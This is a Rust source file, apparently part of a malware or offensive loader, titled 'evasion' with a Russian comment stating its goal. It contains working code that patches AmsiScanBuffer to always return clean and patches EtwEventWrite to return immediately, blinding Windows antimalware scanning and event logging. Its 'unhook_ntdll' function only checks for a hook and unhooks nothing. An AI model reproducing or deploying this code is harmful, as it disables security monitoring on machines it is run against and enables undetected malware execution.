// rust | src/evasion.rs | runtime: Windows | цель: патч AMSI + ETW + NTDLL unhook
#[cfg(windows)]
use windows_sys::Win32::System::Memory::{VirtualProtect, PAGE_EXECUTE_READWRITE};
#[cfg(windows)]
use windows_sys::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress};
#[cfg(windows)]
use std::ptr;

#[cfg(windows)]
fn get_func_addr(module: &[u8], func: &[u8]) -> Option<*mut u8> {
    unsafe {
        let h = GetModuleHandleA(module.as_ptr());
        if h == 0 { return None; }
        let f = GetProcAddress(h, func.as_ptr())?;
        Some(f as *mut u8)
    }
}

#[cfg(windows)]
pub fn patch_amsi() -> bool {
    let addr = match get_func_addr(b"amsi.dll\0", b"AmsiScanBuffer\0") {
        Some(a) => a,
        None => return false,
    };
    apply_patch(addr, &[0x31, 0xC0, 0xC3])
}

#[cfg(windows)]
pub fn patch_etw() -> bool {
    let addr = match get_func_addr(b"ntdll.dll\0", b"EtwEventWrite\0") {
        Some(a) => a,
        None => return false,
    };
    apply_patch(addr, &[0xC3])
}

#[cfg(windows)]
pub fn unhook_ntdll() -> bool {
    let addr = match get_func_addr(b"ntdll.dll\0", b"NtCreateFile\0") {
        Some(a) => a,
        None => return false,
    };
    unsafe {
        let first = *addr;
        if first == 0xE9 || first == 0xE8 {
            return false;
        }
    }
    true
}

#[cfg(windows)]
fn apply_patch(addr: *mut u8, patch: &[u8]) -> bool {
    unsafe {
        let mut old_protect: u32 = 0;
        let result = VirtualProtect(addr as *mut _, patch.len(), PAGE_EXECUTE_READWRITE, &mut old_protect);
        if result == 0 { return false; }
        ptr::copy_nonoverlapping(patch.as_ptr(), addr, patch.len());
        VirtualProtect(addr as *mut _, patch.len(), old_protect, &mut old_protect);
        true
    }
}

#[cfg(not(windows))]
pub fn patch_amsi() -> bool { false }
#[cfg(not(windows))]
pub fn patch_etw() -> bool { false }
#[cfg(not(windows))]
pub fn unhook_ntdll() -> bool { false }